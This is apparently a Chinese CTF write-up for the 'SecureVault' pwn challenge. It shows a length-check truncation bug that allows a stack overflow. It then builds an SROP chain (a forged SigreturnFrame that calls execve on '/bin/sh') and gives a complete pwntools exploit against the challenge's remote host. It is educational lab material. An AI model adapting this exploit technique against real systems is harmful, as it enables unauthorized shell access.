
> 题目链接：[SecureVault | CTF+](https://www.ctfplus.cn/problem-detail/2119756671495442432/description?problemBankId=2119756644949692416)
> 个人博客：[AllKeyboard的小屋](https://allkeyboardcx.github.io/)

> 题目描述：这是一个所谓的加密保险箱系统，据说这套系统为了追求极致性能，手写了原生系统调用，号称"比标准库快 0.001 毫秒"。不过，里面到底锁着什么？

# 目录

- [IDA逆向](#IDA%E9%80%86%E5%90%91)
- [攻击方向与脚本编写](#%E6%94%BB%E5%87%BB%E6%96%B9%E5%90%91%E4%B8%8E%E8%84%9A%E6%9C%AC%E7%BC%96%E5%86%99)
	- [攻击思路：SROP](#%E6%94%BB%E5%87%BB%E6%80%9D%E8%B7%AF%EF%BC%9ASROP)
- [exp](#exp)

# 基础信息

![Pasted image 20261129164415.png](<../content/binary/question ctf 2026/img/Pasted image 20261129164415.png>)

- 64位，动态链接，只开了NX和Partial RELRO

# IDA逆向

![Pasted image 20261129164555.png](<../content/binary/question ctf 2026/img/Pasted image 20261129164555.png>)

是一个简单的存储+加密程序，这是一个store函数，全部都用的是 系统调用，感觉在强烈提示我们用 SROP 或者 系统调用

store函数先是读取长度，然后调用read syscall，写入数据到 vault上，

![Pasted image 20261129164741.png](<../content/binary/question ctf 2026/img/Pasted image 20261129164741.png>)

![Pasted image 20261129164750.png](<../content/binary/question ctf 2026/img/Pasted image 20261129164750.png>)

encrypt函数会读取输入长度，再对 v1 写入数据，v1在栈上，但是我们这里是读取的uint16，并且不能大于0x40，乍一看并不能栈溢出

`if ( (unsigned __int8)uint16 > 0x40u )`

观察到 encrypt 函数在做条件判断时，会把我们的int16做高位截断，所以我们只要让低4位小于 0x40即可

# 攻击方向与脚本编写

先看看有没有适合SROP的gadgets

![Pasted image 20261129165032.png](<../content/binary/question ctf 2026/img/Pasted image 20261129165032.png>)

- 有syscall

![Pasted image 20261129165128.png](<../content/binary/question ctf 2026/img/Pasted image 20261129165128.png>)

暂时没发现能修改 rax 的gadgets

![Pasted image 20261129165221.png](<../content/binary/question ctf 2026/img/Pasted image 20261129165221.png>)

没有sh

但是我们观察下来，能找到几个可能能用得上的gadgets：

```
0x000000000040110d : pop rbp ; ret
0x00000000004011ed : mov eax, dword ptr [rbp - 4] ; leave ; ret
0x000000000040112d : syscall
```
![Pasted image 20261129165950.png](<../content/binary/question ctf 2026/img/Pasted image 20261129165950.png>)

备注：其实这里默认 ROPgadgets是不会扫描到ret的，因为它一碰到syscall就会直接返回
要想确实想确认有没有，一个方法是IDA，另一个则是利用 pwntools：

```python
elf = ELF('./chall')
rop = ROP(elf)
print(rop.syscall)
```

---

目前我们的gadgets已经可以设置系统调用号为 15，并且 有存储 SigreturnFrame的地址，就是store那里

## 攻击思路：SROP

SROP（Sigreturn-Oriented Programming，信号返回导向编程）是一种利用操作系统信号处理机制进行攻击的漏洞利用技术。它的核心原理在于**伪造信号帧**，欺骗内核恢复攻击者预设的寄存器状态，从而以极少的依赖实现任意系统调用或控制流劫持。其中，sigreturn的系统调用号为 15

利用store函数在 vault 处写入：

```
15
0xdeadbeaf    # 由于我们有leave的gadgets，所以用于pop rbp
syscall
SigreturnFrame
"/bin/sh\x00"
```

接着在 encrypt 函数栈溢出，通过 pop rbp gadgets 设置 栈基址，然后调用 mov eax，进而设置好eax，然后执行SROP

先写栈溢出代码，如何溢出的决定了我们如何在vault上布局

```python
# 栈溢出
p.recvuntil(b'> ')
p.sendline(b'2')
p.recvuntil("[+] 请输入消息长度:".encode())
p.sendline(str(1<<8).encode())
p.recvuntil("[+] 请输入消息: ")
vault=0x404040
pop_rbp=0x000000000040110d
set_rax_pivot=0x00000000004011ed
payload=cyclic(0x50)+p64(0)+p64(pop_rbp)+p64(vault+0x4)+p64(set_rax_pivot)
p.sendline(payload)
```

由于我们把rbp设置为了vault+0x4，所以我们应该先把vault一开始设置为15，然后再加一个任意值用于抵消 leave中pop rbp对栈的影响

我们开始布局 vault

```python
# 伪造frame
frame=SigreturnFrame()
frame.rax=constants.SYS_execve
frame.rdi=vault+0x200
frame.rsi=0
frame.rdx=0
frame.rip=syscall

# 存储 /bin/sh，配合之前的栈溢出设置好参数和数据
vault_data = flat({
0x000: p32(15),
0x004: p64(0xdeadbeef),
0x00c: p64(syscall),
0x014: bytes(frame),
0x200: b'/bin/sh\x00',
}, filler=b'\x00')
```

最后就能成功getshell！

![Pasted image 20261129191641.png](<../content/binary/question ctf 2026/img/Pasted image 20261129191641.png>)

远程靶机：

![Pasted image 20261129191758.png](<../content/binary/question ctf 2026/img/Pasted image 20261129191758.png>)

> [!WARNING]
> 这里需要注意的是，打远程最终getshell后，flag并不在程序目录下，
> 这时候可以用：`find / -name "flag"` 命令来全局搜寻 flag 文件

# exp

```python
from pwn import *

context.terminal = ['tmux', 'new-window']
context.arch = 'amd64'
context.log_level='debug'

# p=process(b'./chall')
# elf = ELF('./chall')
p=remote('nc1.ctfplus.cn',36311)

# 布局 vault
# frame伪造
syscall=0x000000000040112d
vault=0x404040
frame=SigreturnFrame()
frame.rax=constants.SYS_execve
frame.rdi=vault+0x200
frame.rsi=0
frame.rdx=0
frame.rip=syscall

vault_data = flat({
0x000: p32(15),
0x004: p64(0xdeadbeef),
0x00c: p64(syscall),
0x014: bytes(frame),
0x200: b'/bin/sh\x00',
}, filler=b'\x00')

# 布局vault
p.recvuntil(b'> ')
p.sendline(b'1')
p.recvuntil("[+] 请输入数据长度:".encode())
p.sendline(str(len(vault_data)).encode())
p.recvuntil("[+] 请输入数据: ")
p.send(vault_data)

# 栈溢出
p.recvuntil(b'> ')
p.sendline(b'2')
p.recvuntil("[+] 请输入消息长度:".encode())
p.sendline(str(1<<8).encode())
p.recvuntil("[+] 请输入消息: ")
pop_rbp=0x000000000040110d
set_rax_pivot=0x00000000004011ed
payload=cyclic(0x50)+p64(0)+p64(pop_rbp)+p64(vault+0x4)+p64(set_rax_pivot)
p.sendline(payload)

p.interactive()
```